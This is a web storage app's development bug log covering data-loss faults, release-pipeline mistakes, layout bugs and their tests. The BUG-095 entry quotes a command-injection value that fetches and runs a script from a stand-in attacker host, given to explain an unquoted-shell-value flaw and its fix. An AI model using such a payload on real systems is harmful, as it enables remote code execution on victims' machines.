# Bug Log

A living record of real bugs encountered and resolved during development. Each entry captures the symptom, root cause, fix, why it wasn't caught earlier, and the test case it suggests. This log feeds directly into the test suite — bugs that have bitten us once should be mechanically prevented from recurring.

---

## BUG-093 — Saving a bucket after switching to it in the menu rewrote its entry, and a delete could hit the previous bucket

**Date:** 2026-12-27 · GitLab #97 · code exam 2026-12-25, BUCK-02 · since v1.66.0 (2026-10-16), whose
remember-on-connect selects the new bucket's entry (`git log -S`) · fixed in v1.70.6

**Symptom.** Connect to bucket A, switch to B with the menu's form, then "Update this bucket…" and Save:
B's saved entry now holds bucket A under B's name. If a folder of B had been opened in the last two
minutes (the listing cache's life), the page kept showing B's files while the connection was A's
again, and deleting a file deleted A's file of that name. The dialog said "from bucket-a", the only sign.

**Root cause (verified by test).** `handleSaveProfile` reads `liveFormData`, which only the splash
form's `onFormChange` updates; the menu's reconnect form isn't wired to it. Connecting to B selected
B's remembered entry, but the save wrote A's form values into it and then set the live credentials to
A.

**Fix.** `handleConnect` sets `liveFormData` to the credentials it connects with, so a save always
uses the connected bucket. Scope: one line; every connect path goes through `handleConnect`.

**Test.** `test/components/app-sidebar-reconnect.test.jsx`, through the real App against the e2e mock
server: B's entry keeps bucket B after the save, and deleting the same-named file the page lists
removes it from B and leaves A whole. Before the fix both fail (B's entry holds `bucket-a`; `same.txt`
left B and A lost it), testbox run 20261227-165731; with it both pass, run 20261227-170358, with all
675 component tests as sideways checks of the other connect and save paths. Not a browser lane: the
fault is App state wiring, which jsdom drives as the browser would.

**Why it wasn't caught earlier.** The save tests filled the splash form, the one form that updates
`liveFormData`.

## BUG-094 — Moving a replaced file larger than 5 GiB copied part of it and deleted the whole source

**Date:** 2026-12-27 · GitLab #97 · code exam 2026-12-25, BUCK-04 (fresh move) · since moves began (v1.25.0,
2026-06-19, `git log` of `move-multipart.js`) · fixed in v1.70.6

**Symptom.** A file listed above 5 GiB is replaced by a larger one before the move runs. The move
copies only the listed number of bytes, then deletes the source; the destination is truncated. On a
bucket without versions the rest of the file is gone.

**Root cause (verified by test).** `copyObjectMultipart` planned its byte ranges from the caller's
`size`, which comes from the listing, though it had just made a `HeadObject` of the source. The ETag
check before the delete (`deleteSourceIfUnchanged`) compares against an ETag taken when the move
began, so a source replaced before that passed it.

**Fix.** The fresh copy takes its size from that `HeadObject` (`ContentLength`) when the provider
sends one, and plans parts from it. A resumed copy is unchanged: it must match the parts already
uploaded, and is filed as #98.

**Test.** `test/move-multipart.test.js` "size from HeadObject, not the listing": a 6 GiB listing of an
8 GiB object is copied to byte 8 GiB − 1; an 8 GiB listing of a 6 GiB object stops at 6 GiB − 1.
Before the fix the first copies to 6 GiB − 1 (run 20261227-165731); with it both pass (run
20261227-170358), with the rest of `move-multipart`, `move-queue` and `move-resume` as sideways checks
in the 1,712 unit tests. No e2e coverage: the harness cannot represent a 5 GiB object.

**Why it wasn't caught earlier.** The mock's `HeadObject` returned no length, and no test replaced a
source between listing and move.

## BUG-095 — The setup guide put link values into shell commands without quotes

**Date:** 2026-12-27 · GitLab #97 · code exam 2026-12-25, BUCK-05 · since the guide's first version
(2026-05-21, `git log -S`) · fixed in v1.70.6

**Symptom.** A link's `#bucket=` (or `#endpoint=`) value appeared unquoted in the guide's
`b2 bucket get`/`update` lines and every "Verify" command, so a crafted link could add a command of its
own to what the person copies into a terminal (`x;curl${IFS}evil.example|sh`).

**Root cause (verified by test).** Only `corsCmd` quoted its values with `shellQuote`; the other
command lines interpolated `ep` and `bkt` directly.

**Fix.** Every command line quotes the endpoint and bucket with `shellQuote`. That quoting is POSIX
only: pasted into PowerShell (the guide has a Windows step), a value with an apostrophe or a curly
quote still ran its own command (QA f2 on !33, BUCKET-31's PowerShell probe). So `SetupGuide` also
prints a bucket only if it uses `A-Z a-z 0-9 . _ -`, and an endpoint only if it uses those and
`: / ~ %`; any other value shows the guide's placeholder, whatever its source (link, form, saved
entry). The key ID and region appear only on `#` comment lines (a comment in PowerShell too); the
key ID can't hold whitespace (url-params.js) and the region comes from a parsed hostname, so
neither can leave its comment.

**Test.** `test/components/setup-guide.test.jsx` "link values are quoted in every command": for each
provider's guide, no command line has the hostile bucket or endpoint outside single quotes, and the
placeholder appears quoted in its place. Before the fix it fails for B2, R2, AWS, Spaces, MinIO and
Generic (run 20261227-165731); with it all seven pass (run 20261227-170358). "values outside a
name's characters are not printed": straight and curly apostrophes in the bucket or endpoint never
reach a command, and ordinary names (capitals, dots, underscores, a port) still do. On b89578c
(quoting only) 14 of the guide's tests fail (run 20261227-173145); with the character check they
pass, with all 685 component tests (run 20261227-173240).

**Why it wasn't caught earlier.** The guide's tests used ordinary names only.

## BUG-092 — A file brought back while "Purge all" was running was still deleted for good

**Date:** 2026-12-25 · GitLab #93 · found by the second QA pass on MR !30 (g1) · in every release up
to v1.70.4 · fixed in v1.70.5

**Symptom.** "Purge all" is running in a folder; someone brings a deleted file back there from
another tab, app or computer. The file is deleted for good a moment later, and nothing says so.

**Root cause (verified by test).** `purgeAllVersions` listed every page of the folder before its first
delete, then deleted from that one list. The gap between a file's listing and its delete grew with
the folder: 0.7 s at 800 entries and about 4.2 s at 5,000 (QA's measurements), about a minute and a
half at 100,000 (arithmetic).

**Fix.** It lists one page, deletes what is hidden on it, then lists the next. A page can end inside
a file, so its last file is left for the next page, which starts after the last whole file: each
file is judged and deleted whole, in one batch, and no page starts from a version that was just
deleted. That also covers the third item of #94 (a lost batch could bring a deleted file back) for
every file that fits on a page. A listing that fails partway now stops the purge with a message; before, nothing had
been deleted yet at that point.

**Not covered.** The gap is about one request, not zero: S3 has no conditional delete for this. One
file with more versions than a page holds is collected over several pages first. The harness's
mock is not a real provider: that providers take a key marker without a version marker (the S3 API
documents it so) is not tested against one.

**Test.** E2E `versioning.test.mjs` "a file brought back while Purge all is running survives": the
Undelete lands as the first delete request leaves. Unit tests cover page sizes, a file cut by a
page's end, one file over several pages, and a failed later listing. **Matched pair**, image
`mcr.microsoft.com/playwright:v1.60.0-noble`, desktop lanes, on the testbox: on b2adf88 (v1.70.4) the new
test fails in chromium, firefox and webkit, `m/back.txt` is gone (run 20261225-111756 in wt93-red);
with the fix it passes in all three, with the rest of `versioning` and `prefix-scope` as sideways
checks (run 20261225-111756 in wt93).

**Why it wasn't caught earlier.** It was known and recorded as not covered under BUG-090, where the
gap was thought to be one request long; QA measured it.

## BUG-091 — Pushing a work branch published a public release before it was checked or approved

**Date:** 2026-12-25 · GitLab #92 · v1.70.3 went out this way · fixed in the repo's tooling (no app release)

**Symptom.** v1.70.3 became a public release, with its HTML file to download, at 03:06 CST, while
its merge request waited for its independent check. The check then found a data-loss fault in it
(BUG-090). The live site follows `main` and was not touched. v1.70.1 and v1.70.2 were also released
before they were merged.

**Root cause (verified).** `.githooks/pre-push` tagged whatever version `package.json` held, on any
branch, and pushed the tag. Any `v*` tag pipeline ran the `release` job. That was written when every
push had a click of its own; work branches have been pushed without one since 2026-12-09.

**Fix.** The hook tags nothing, and tags start no pipeline. The `release` job runs only for a push
to `main`, after every blocking job there passed, publishes the `package.json` version if it has no
release, and creates the tag at the merge commit. It stops when the tag already sits on another
commit, or when GitLab can't say whether the release exists. `npm install` no longer sets
`push.followTags`. No other fleet repo's pre-push hook creates tags (searched `~/dev`).

**Not covered.** The job creating the tag and release on GitLab itself: only a real `main` pipeline
with a new version shows that. A branch cut before this fix still has the old hook and pipeline
file until it takes `main`.

**Why it wasn't caught earlier.** The rule "the tag push rides on the push you already confirmed"
was true when written; nothing tied it to the later change of when pushes need a click.

**Test case.** `test/source-invariants.test.js` runs the real hook on a branch push and asserts no
`git tag` or `git push`. `test/release.test.js` runs the real script against a stand-in API.
`test/e2e-matrix-helpers.test.js` guards the pipeline rules. All three fail on 97d4025.

## BUG-090 — Undelete, then "Purge all", permanently deleted the restored file

**Date:** 2026-12-25 · found by the independent QA of MR !30 · present since v1.0.0 (74d669c,
2026-05-21) · fixed in v1.70.4

**Symptom.** Delete a file on a versioned bucket, bring it back with Undelete in the Hidden
versions panel, press "Purge all": the restored file is gone for good. The same when the Undelete
was done in another tab after the panel loaded. v1.70.3's dialog text recommended that order.

**Root cause (verified by test).** Undelete removes the marker, which makes the version under it
current. The panel dropped only the marker's row and kept the content's row as "Old version".
`purgeAllVersions` deleted the loaded rows by version id, without asking whether they were still
hidden. The stale row's own delete button pointed at the live file too.

**Fix.** `purgeAllVersions` lists the folder afresh and deletes only what that listing says is
hidden. The loaded rows are only compared against: a key whose hidden versions differ from what the
panel showed is left alone and named in the panel. A failed listing deletes nothing. After an
Undelete the panel drops that file's rows and lists again. In the same function, from the same QA:
a batch lost to the network counts every version in it (it counted as one), the panel lists what is
left after a failure, and Escape or a click outside no longer hides a running purge.

**Not covered.** S3 has no "delete if still hidden", so an Undelete made elsewhere between the
fresh listing and its delete is not caught. A row whose file was brought back in another tab still
offers the single-row delete until the panel is refreshed.

**Test.** E2E `versioning.test.mjs`: Undelete in the panel, then Purge all; and Undelete in a second
tab. Component and unit tests cover the rest. **Matched pair**, image
`mcr.microsoft.com/playwright:v1.60.0-noble`, desktop lanes, on the testbox: on d621084 (v1.70.3)
both Undelete arms fail in chromium, firefox and webkit, `m/back.txt` is gone (run 20261225-031020);
with the fix they pass in all three (run 20261225-031409), and in 8 more Firefox rounds
(20261225-032558). In the first of those runs the older "delete marker then undelete" test failed
once in Firefox: its dialog never opened. Likely the page jump after an upload (#81), not proven;
it now waits for that with `waitForUploadsSettled`.

**Why it wasn't caught earlier.** Undelete and Purge all were only ever tested apart, and until
v1.70.3 the mock could not delete by version id in a batch.

## BUG-089 — The "Purge all" confirmation promised that deleted files would come back

**Date:** 2026-12-25 · found by the KB-206 code review's verification (NEW-1) · fixed in v1.70.3

**Symptom.** The dialog said delete markers "will also be removed, which will undelete those
files — their previous versions will reappear in the listing". Purge all destroys them: one
deleted file, in any folder, is enough. Someone pressing it to bring files back lost them for good.

**Root cause (verified by the review's test on v1.70.2).** The text describes removing a delete
marker alone. `collectHiddenVersions` also returns every version under the marker (none is
`IsLatest`), so the same purge deletes the content too.

**Fix.** Words only: the dialog names the bucket and the folder (or the whole bucket), says every
old version and all deleted files there are permanently deleted, including any not loaded yet, that
it can't be undone, and that a single file's own Undelete is the way to bring it back. What the
purge deletes inside the folder is unchanged. The single-row dialogs, which describe removing one
marker, were already right.

**Test.** Component `test/components/hidden-versions.test.jsx` "what the Purge all dialog says"
(three tests). All three fail on the old text
(testbox run 20261225-024632) and pass after (run 20261225-023949). E2E `versioning.test.mjs` now has a deleted file in the purged folder and
asserts that nothing of it is left.

**Why it wasn't caught earlier.** No test read the dialog, and the mock ignored `VersionId` in a
batch delete, so what a purge does to a deleted file could not be seen end to end.

## BUG-088 — "Purge all" in a folder permanently deleted versions outside it

**Date:** 2026-12-25 · found by the KB-206 code review (BUCK-01) · present since v1.16.0
(2026-06-08, commit 0c7b52b) · fixed in v1.70.3

**Symptom.** Hidden versions → "Purge all" inside a folder with more than one page of version
entries (1,000 on S3 and B2, current versions included), with pages still unloaded, permanently
deleted old versions and delete markers of every key that sorts after the last loaded entry in the
whole bucket. Soft-deleted files outside the folder lost all their content. Current versions
survived. The dialog closed as if it had worked. There is no undo: the deletes name version ids.

**Root cause (verified by test).** `purgeAllVersions` (`purge-versions.js`) sent
`Prefix: km ? undefined : prefix`, on the belief that only the first request needs it. S3 does not
carry the prefix over: a request with a `KeyMarker` and no `Prefix` lists the bucket from that key
on, and the function deletes what it lists. The loop sent the prefix on every page until the
extraction in 0c7b52b.

**Fix.** The prefix goes with every request. As a second guard, rows whose key does not start with
the prefix are dropped before the delete. Blast radius: this function only; `HiddenVersions.jsx` is
its one caller. Other instances of the class: none. Read: `delete-queue`, `move-queue` (source and
destination scans), `crawl-prefix`, `dedup-scan`, `multipart-uploads`, `upload-queue`
(`collectParts`), `list-objects`, `MovePickerModal`; each sends its prefix or key on every page.

**Test.** Unit `test/purge-versions.test.js`: every follow-up listing carries the folder and the
markers of the page before (reads the requests); a listing that returns keys outside the folder
gets none of them deleted. E2E `test/e2e/browser/versioning.test.mjs` "Purge all stays inside the
open folder": every version listing in the mock's request log names the folder, the folder's old
versions are gone (presence), and every version and marker outside it is still there. The mock now
pages ListObjectVersions as S3 does and honours `VersionId` in DeleteObjects (self-tests in
`server.test.mjs`). **Matched pair**, image `mcr.microsoft.com/playwright:v1.60.0-noble`, desktop
lanes, on the testbox:
- **PRE** (main 4d8e00c + the tests): unit run 20261225-022248, both new unit tests fail
  (`Prefix: undefined`; `docs-old/` and `z/` rows deleted). Browser run 20261225-023059: chromium,
  firefox and webkit fail (the second listing names no folder). With that check skipped, run
  20261225-023502 fails in all three because `z/1.txt`'s old version and all of the deleted
  `z/gone.txt` are gone.
- **POST** (the fix) run 20261225-023949: unit, mock self-tests and the browser spec pass in chromium, firefox and
  webkit, with `prefix-scope`, `smoke` and `layout-a` as sideways checks (24/0/0 on each).
- **Harness fidelity:** the page size is set to 2 in the mock instead of seeding over 1,000
  entries. No run against a real provider.

**Why it wasn't caught earlier.** The unit test ran exactly this case with `prefix: 'docs/'`, but
returned canned pages and never read the request; its canned rows even lay outside `docs/`. The
mock answered every version listing in one page and ignored `VersionId` in a batch delete, so no
end-to-end test of "Purge all" was possible, and none said so.

## BUG-087 — An already-gone ZIP copy got the "in use by another tab" message

**Date:** 2026-12-05 · GitLab #86 · present since v1.70.1 · fixed in v1.70.2

**Symptom.** In Storage & Privacy → Browser storage use, Delete on a ZIP copy that another tab
or the start-up sweep had already removed said the browser refused because the copy was in use,
"perhaps by a download running in another tab", then dropped the row. It could send the user
looking for a tab that does not exist. Found by QA pass 2 on MR !28.

**Root cause (verified in code).** `deleteAppOpfsFile` (`zip-prefetch.js`) returned `false` for
every `removeEntry` error, `NotFoundError` included, and `StorageUse.removeCopy` reads `false` as
"refused".

**Fix.** `deleteAppOpfsFile` returns whether the file is gone afterwards: `NotFoundError` is
`true`; any other error (`NoModificationAllowedError`, a lock) stays `false`. The view then
treats a gone copy as deleted, and a finished job's record goes with it, as for any Delete. The
other caller, `sweepFinishedStaging`, ignores the difference (App.jsx drops its return value).

**Test.** Unit `test/zip-prefetch.test.js` "deleteAppOpfsFile": a missing file is now `true`; a
locked file is `false`. Component `test/components/storage-modal.test.jsx` "a copy that is
already gone counts as deleted": fails before the fix (no record removed, refusal shown),
passes after; the existing "a delete the browser refuses … says so" still passes.

**Why it wasn't caught earlier.** The refusal message was added in v1.70.1's QA fix and tested
only with a lock error; "already gone" was folded into the same `false`.

## BUG-086 — Storage view: Delete cut to "De" at 1280 px, and words broken mid-word

**Date:** 2026-12-05 · GitLab #85, #87 · #85 regressed in v1.70.1; #87 present since v1.70.0 ·
fixed in v1.70.2

**Symptom.** In Storage & Privacy → Browser storage use, at a 1280 px window the ZIP-copy table
was 568 px wide in a 530 px modal body, so every Delete button showed as "De" until scrolled
sideways (on a phone, 568 in 317). The overview table broke words mid-word ("r/emoved",
"minu/tes"). Found by QA pass 2 on MR !28.

**Root cause (verified by measurement).** The view reused the inspector's key/value table
classes: `.sv-key` is `white-space: nowrap`, so the long internal file name
`bucketer-zip-<uuid>.zip` (and a title that falls back to it) set the column's width; `.sv-val`
is `word-break: break-all`, made for keys and URLs, so prose broke anywhere. v1.70.1 fixed the
state column alone with `word-break: normal`, which stopped it shrinking to absorb the overflow:
that is the #85 regression.

**Fix.** Both tables in `StorageUse.jsx` get `.sv-use`, which lets the key column wrap
(`white-space: normal`), breaks values between words (`word-break: normal; overflow-wrap:
break-word`), and lets only file names (`.sv-file-name`: the row's title and the internal name)
wrap anywhere. Scoped to this view: the inspector's other tables keep their rules.

**Test.** E2E `test/e2e/browser/storage-use.test.mjs` "#85 #87": at 1280 and 390 px, each
Delete lies inside the modal body, no word outside a file name spans two lines, and every row
still shows its internal name (presence). **Matched pair**, image
`mcr.microsoft.com/playwright:v1.60.0-noble`, desktop lanes, on the testbox:
- **PRE** (main 6e57aa5 + the spec, run 20261205-001532): chromium and firefox fail both new arms
  (1280 and 390); the three #83 arms pass in both. WebKit skips all (no OPFS in this harness).
- **POST** (the fix, run 20261205-001627, with `storage-wipe`, `download-zip`, `versioning`,
  `smoke`, `journeys` as sideways checks): chromium 20/0/1, firefox 20/0/1, webkit 12/0/9.
- **Harness fidelity:** WebKit exposes no OPFS here, so the layout arms skip there; the CSS has
  no engine-specific part, but Safari's layout is not measured by this spec.

**Why it wasn't caught earlier.** The v1.70.1 fix was checked on the one column it changed; no
test measured the table against the modal at a laptop width.

## BUG-085 — Finished ZIP downloads kept a full copy in browser storage forever (349 GiB on one Firefox)

**Date:** 2026-12-04 · GitLab #83 · present since v1.46.0 (ZIP download) · fixed in v1.70.0

**Symptom.** On the operator's Firefox, Bucketer's site storage held 348.5 GiB (374,229,068,350
bytes, the whole `storage/default/https+++bucketer.hidayahtech.net/fs` folder). It was six
`bucketer-zip-<job>.zip` staging files: ZIPs already saved to Downloads, so each took its size
twice. Firefox's Manage Data did not show the space, and Storage & Privacy showed no sizes and
nothing for staged ZIPs, so the only sign was a full disk.

**Root cause (verified in code; sizes verified on his disk with a read-only query of Firefox's
OPFS index).** When a ZIP job finishes, `handleZipStart` (`App.jsx`) marks it DONE, `exportZip`
hands the browser a blob URL of the staging file (the browser saves a copy), and sets
`exportedAt`. Nothing removed the staging file afterwards. Only `api.discard` did, from the
per-bucket "Confirmed complete" list. The startup sweep (`sweepOrphanTemps`) removes only aged
`bucketer-tmp-*`. BUG-074 (#78) had already listed this as not addressed. Not checked: why
Firefox's Manage Data didn't count the files (the index marked them `tracked = 0`).

**Fix.** `zip-prefetch.js`: `sweepFinishedStaging` runs at app start, after `sweepOrphanTemps`.
It removes a staged ZIP when its job was exported at least `STAGING_KEEP_AFTER_EXPORT_MS` (24 h)
ago, or when its job record is gone. It keeps the copy if the job lookup throws. It can't remove
the copy at export: a blob-URL download gives no signal for when the browser has finished
reading the file. Unexported finished jobs ("Save the ZIP again") and unfinished jobs (resume)
keep theirs. New `listAppOpfsFiles` / `deleteAppOpfsFile` (refuses names outside `bucketer-zip-`
/ `bucketer-tmp-`) back a new first section of Storage & Privacy, "Browser storage use"
(`StorageUse.jsx`). It shows the browser's estimate, what each kind of stored data takes, and
every ZIP copy with its download, state, date and size. Each copy has a Delete, and "Delete all
ZIP copies" asks first, then keeps connections, settings and records. Deleting a finished job's
copy also removes that job's record, as Discard does. A copy being written in this tab can't be
deleted. Saved duplicate scans get a count and a Clear (`countScanResults` /
`clearAllScanResults`). Same class elsewhere: prefetch temps were already swept by age, and
Clear all app data already removes both kinds (BUG-074).

**Test.** Unit: `test/zip-prefetch.test.js` (listAppOpfsFiles, deleteAppOpfsFile,
sweepFinishedStaging: old export removed, missing job removed, recent export, unexported and
paused kept, failing lookup kept, best-effort). `test/dedup-scan-store.test.js` (count and
clear). Component: `test/components/storage-modal.test.jsx` "browser storage use (#83)": list,
single Delete, Delete all with its confirm, a live job blocked. E2E:
`test/e2e/browser/storage-use.test.mjs`. **Matched pair**, image
`mcr.microsoft.com/playwright:v1.60.0-noble`, desktop lanes, on the testbox:
- **PRE** (main 5ee0092 + the spec, testbox run 20261204-144120):
  chromium 0/2 and firefox 0/2. The left-over ZIP is still listed after the reload, and the
  sweep precondition fails. WebKit 2 skipped.
- **POST** (the fix, testbox run 20261204-144313): chromium 2/2, firefox 2/2, webkit 2 skipped.
- **Sideways, POST:** `download-zip.test.mjs` and `storage-wipe.test.mjs` pass on chromium 5/0/1,
  firefox 5/0/1, webkit 2/0/4 (testbox run 20261204-144357).
- **Harness fidelity:** WebKit exposes no OPFS in this harness, so both new tests skip there.
  "Exported a day ago" needs a job record and a clock a day ahead, which the e2e harness cannot
  represent; that half is covered by unit tests only.

**Why it wasn't caught earlier.** The ZIP design kept staging for "Save the ZIP again" and never
said when an exported copy goes. BUG-074 named the gap and left it open. No test or view looked
at how much OPFS held after a finished job. Every spec checked the ZIP's contents, never what was
left behind.

**QA pass 1 (independent, MR !28 at 60e501e1), fixed before merge in v1.70.1.**
- MEDIUM: in Chromium, Delete on a copy the browser was still saving cancelled the save. Now a copy sent to
  Downloads less than `STAGING_KEEP_AFTER_EXPORT_MS` ago is deleted only after a warning that the save may still be
  running, and Delete all leaves it. The row's state reads "Sent to Downloads", because Bucketer knows only that it
  handed the file over.
- Smalls: a delete the browser refused (a file another tab has open) said nothing; it now shows a message. The state
  column broke mid-word; it now breaks only between words. A row named the folder; it now names the ZIP, with the
  folder under it. The 24 h boundary was unpinned; it is now pinned at exactly the keep and one millisecond under.
- Tests: 4 new component tests that fail at 60e501e1 and pass with the fix, plus a boundary unit test. New e2e arm
  "a copy sent to Downloads a minute ago is not deleted on one click; the confirm deletes it". Matched pair on the
  testbox, same image, desktop:
  - PRE (60e501e1 + the spec, runs 20261204-172213 and, with the rewritten spec below, 20261204-173313): chromium
    and firefox fail that arm (no warning; Delete acted at once). WebKit skips it.
  - POST (run 20261204-172250, with `download-zip` and `storage-wipe`): chromium 8/0/1, firefox 8/0/1, webkit 2/0/7.
  - The spec's own race: MR pipeline 420 failed every Firefox lane on arm 1. The app's start-up sweep removed the
    freshly seeded orphan before the test's precondition read it. The app did what it should. The view arms now
    give their copies job records the sweep always keeps, and arm 1 has no precondition read. POST, rewritten spec:
    all 9 engine × device lanes (run 20261204-173420) pass, and Firefox × 3 devices pass again (run
    20261204-173515).
  - The cancelled save itself was shown by the QA pass's own probe in Chromium. The arm checks the guard, not the
    browser's save.

## BUG-084 — The in-app "What's new" showed only titles for every release since v1.45.0

**Date:** 2026-10-17 · present v1.45.0 through v1.68.2 · fixed in v1.69.0

**Symptom.** The "What's new" window listed 57 releases (all 51 from v1.45.0 to v1.68.2, plus
v1.21.0–v1.22.4) as a version, a date and a title with nothing beneath. Someone checking what an
update changed, before or after entering credentials, learned nothing. The same window also carried all 196
releases, 115 KB of the 858 KB page (41 of 292 KB gzipped, 14.2%).

**Root cause (verified).** `parseChangelog` in `build.mjs` kept only `- ` bullet lines and
continuation lines glued to a bullet. CHANGELOG entries moved to paragraphs at v1.45.0, so those
entries parsed to `changes: []`. Same class as BUG-083 (Releases), whose fix covered only
`scripts/release.mjs`. Evidence: the v1.68.2 `src/lib/changelog.js` has `changes: []` for those 57
versions.

**Fix.** The parser moved to `scripts/changelog-parse.mjs`. A non-bullet line after a blank line
(or the heading) now starts a `{ para }` item, which the modal renders as `<p>`. `###` sub-headings
are skipped, as before. `build.mjs` writes only the newest 10 entries (`IN_APP_RELEASES`), and the
modal links to `CHANGELOG.md` on GitLab for the rest. New prod build invariant: every in-app entry
has text. Side effect, old entries only: five pre-v1.32 entries (v1.31.0, v1.30.0, v1.23.0,
v1.17.0, v1.16.0) no longer glue a trailing paragraph or `### heading` onto the previous bullet.
Those entries are no longer in the app. The page is now 755 KB raw, 255 KB gzipped, with the
changelog at 11 KB (4 KB gzipped).

**Test.** `test/build.test.js` "in-app changelog is the newest releases, with their text": checks
the generated file has ≤10 entries, the newest in order, each with text, and checks a parser case
for prose. `test/components/changelog-modal.test.jsx`: every paragraph renders, and the GitLab link
renders. The #50 bullet tests now run the parser on the whole CHANGELOG.md.
**PRE** (v1.68.2 generated `changelog.js`): build test fails ("in-app changelog holds 196 entries,
expected at most 10"); component test fails ("the in-app changelog must contain prose
paragraphs"). **POST:** both pass; `npm test` 1667/1667, `npm run test:ui` 649/649. No e2e
coverage: no browser spec opens the changelog window.

**Why it wasn't caught earlier.** The modal tests checked that an entry and the current version
rendered, never that an entry had text. A title-only entry still looks deliberate. Same rule as BUG-083: generated text needs a
non-empty assertion on the real input.

## BUG-083 — Every GitLab Release since v1.45.0 published with an empty description

**Date:** 2026-10-17 · present through v1.67.1 · fixed in v1.67.2

**Symptom.** The Releases page showed a title and assets but no notes for every Release from v1.45.0
to v1.67.1; anyone reading a Release, or comparing what a version changed, saw nothing. The six
from v1.63.4 to v1.67.1 were filled in by hand on 2026-10-17; the 22 from v1.45.0 to v1.63.3 are
still empty.

**Root cause (verified).** `scripts/release.mjs` built the description from the version's CHANGELOG
section by keeping only lines whose trimmed text starts with `- `. CHANGELOG entries moved from
bullet lists to paragraphs; from v1.45.0 on, no line matched and the description was `''`. The
release job still exited 0, so CI stayed green. Evidence: the Releases API reports description
length 0 for v1.45.0–v1.63.3 and v1.67.1 and non-zero for bullet-style v1.36.0–v1.44.3.

**Fix.** The CHANGELOG lookup moved to `scripts/changelog-release.mjs` (`releaseNotes`), which
returns the title and the section's whole body, trimmed; `release.mjs` uses it. Bullet entries come
out as before. Older empty Releases were not backfilled.

**Test.** New `test/changelog-release.test.js`: prose body kept, bullets kept, empty body → `''`,
unknown version → `null`, and the real CHANGELOG's top entry has a non-empty description.
**PRE** (old bullet-only logic): 3/5, the prose and real-CHANGELOG cases fail with description `''`.
**POST:** 5/5. The CI release job itself is exercised only by the v1.67.2 tag pipeline: its Release
must show this version's text.

**Why it wasn't caught earlier.** The release script had no test, and an empty description is not an
error to the API or to CI. Nobody read the Releases page between v1.45.0 and the MR !22 write-up.
Rule: generated public text needs a test that asserts it is non-empty for the real input.

## BUG-082 — On a phone, selecting the first row made every row jump 122 px down the page

**Date:** 2026-10-17 · present through v1.67.0 · fixed in v1.67.1

**Symptom.** One red local lane: firefox × Pixel 5, `batch.test.mjs` "selecting two of three files
and batch-deleting removes only those two", failed with `locator.check: Element is outside of the
viewport` on c.txt's checkbox. It failed 3/3 on v1.66.0 (dc75008) and 2/3 on v1.67.0's tree. For a
user on a phone, ticking one row shifts every row below it ~122 px down, so a quick second tap can
land on a different row than the one aimed at, ahead of a batch delete or move.

**Root cause (verified).** The batch bar renders in the document flow above the file list and only
exists while something is selected. The first selection inserts it (114 px tall at 393 px wide, plus
margin), and every row below moves down by its height. No engine compensates: probing chromium and
firefox on Pixel 5 (`.claude-scratch/repro-batch.mjs` in the BUCKET-8 worktree) shows c.txt's
checkbox going from viewport y≈650 to 772 with `scrollY` unchanged, past a 727 px viewport. In the
spec, Playwright scrolls c.txt into view, then the bar lands, so the click point is off-screen.
Chromium and webkit passed only because their render timing put the bar in place before the scroll.

**Fix.** At ≤640 px the batch bar is fixed to the bottom of the screen, as in the layout A mockup
(`mockups/ia/_src/components.css` `.batchbar`), so it moves nothing when it appears. While a
selection exists, Browser's root gets `browser-has-selection`, which adds 10rem of bottom padding so
the last rows can scroll clear of the bar, and `html:has(.browser-has-selection)` sets the same
`scroll-padding-bottom`, so a row brought into view by focus or scrolling is not left under the bar.
Without the scroll padding, the spec's next click landed on the bar instead of the row. Desktop
keeps the in-flow bar (the mockup's desktop bar is sticky at the top of the list), so a smaller
shift remains there by design. Firefox before 121 lacks `:has()`; there the scroll padding is absent
and a row can sit under the bar until scrolled.

**Test.** New: `batch.test.mjs` "selecting the first row does not move the rows below it" asserts
c.txt's document y is unchanged after the first selection, next to the bar showing "1 file
selected" (skips above 640 px). Matched pair, image `mcr.microsoft.com/playwright:v1.60.0-noble`
(chromium-1223, firefox-1522, webkit-2287), `E2E_FILES=batch.test.mjs`, desktop + Pixel 5 + iPhone 13:
**PRE v1.67.0 (0dde1e0) + new spec:** fails on all 6 phone lanes (y 1285.6 → 1407.6, a 121–122 px
shift), skipped on the 3 desktop lanes. **POST:** passes on all 6 phone lanes. Sideways, POST,
12 specs (batch, issue-49-mobile-actions, dnd, move-resume, move-unicode-key, download-selection,
layout-a, smoke, keyboard, contrast, look-b, issue-3-mobile): 38/38 on each phone lane, 37 + 1 skip on
each desktop lane. The original red lane, firefox × Pixel 5 `batch.test.mjs`: 3/3 runs green.

**Why it wasn't caught earlier.** The spec forced its clicks (`check({ force: true })`) because rows
re-render after uploads, which hid the moving target on chromium; the batch bar's mobile work
(v1.64.0, M1/P1) checked that it fits on screen, not that its arrival leaves the list still. The
browser matrix runs in CI only, and CI's timing had kept this lane green. Rule: a UI element that
appears in response to a tap must not move what is under the next tap; assert document position,
not just visibility.

## BUG-081 — On mobile WebKit in dark mode, v1.64.x lost its page background; file names read at 2.06:1

**Date:** 2026-10-16 · v1.64.0 and v1.64.1 affected (never on `main`) · absent in v1.65.0

**Symptom.** v1.64.1's tag pipeline (https://gitlab.com/hidayahtech/bucketer/-/pipelines/2957730289)
failed both WebKit mobile lanes (iPhone 13, Pixel 5): `contrast.test.mjs` dark,
".file-name-previewable: 2.06:1 is below 4.5:1". Auto-retry queued both lanes; that red blocks
v1.64.1's `release` job, so v1.64.1, like v1.64.0, has no GitLab Release. Nobody was affected:
MR !22 was never merged and production stayed on v1.63.5.

**Root cause (partly verified).** Verified: on WebKit with a mobile device profile and v1.64.1's CSS,
`<body>` resolves as if it had no parent. Its computed `--bg`/`--text` are empty, `color-scheme` is
`normal`, colour is initial black and font-size is 16 px rather than the inherited 15 px. So
`background: var(--bg)` falls back to transparent, every ancestor of the file name is transparent, and
the spec measures the light accent against its white fallback. `<html>` itself is correct (`--bg`
`#1a1b1e`). The same build on desktop WebKit, and v1.65.0 on the same mobile lane, resolve `<body>`
normally (probe output in the BUCKET-6 handoff). Hypothesis, not isolated: a WebKit style-resolution
quirk triggered by something in v1.64.x's stylesheet that look B's rewrite removed. Adding
`-webkit-text-size-adjust: 100%` to v1.64.1 did not change it.

**Fix.** None in code: v1.65.0 (look B) does not show it. Evidence, image
`mcr.microsoft.com/playwright:v1.60.0-noble` (webkit-2287), lane webkit × iPhone 13,
`E2E_FILES=contrast.test.mjs`. **v1.64.1 (261d624):** 1 pass / 1 fail, "2.06:1 (dark)", reproducing
CI exactly. **v1.65.0 (5d48253):** 2/2. v1.65.0 on every mobile lane (chromium, firefox and webkit ×
iPhone 13 and Pixel 5) with `contrast` + `look-b`: 3/3 on each of 6 lanes.

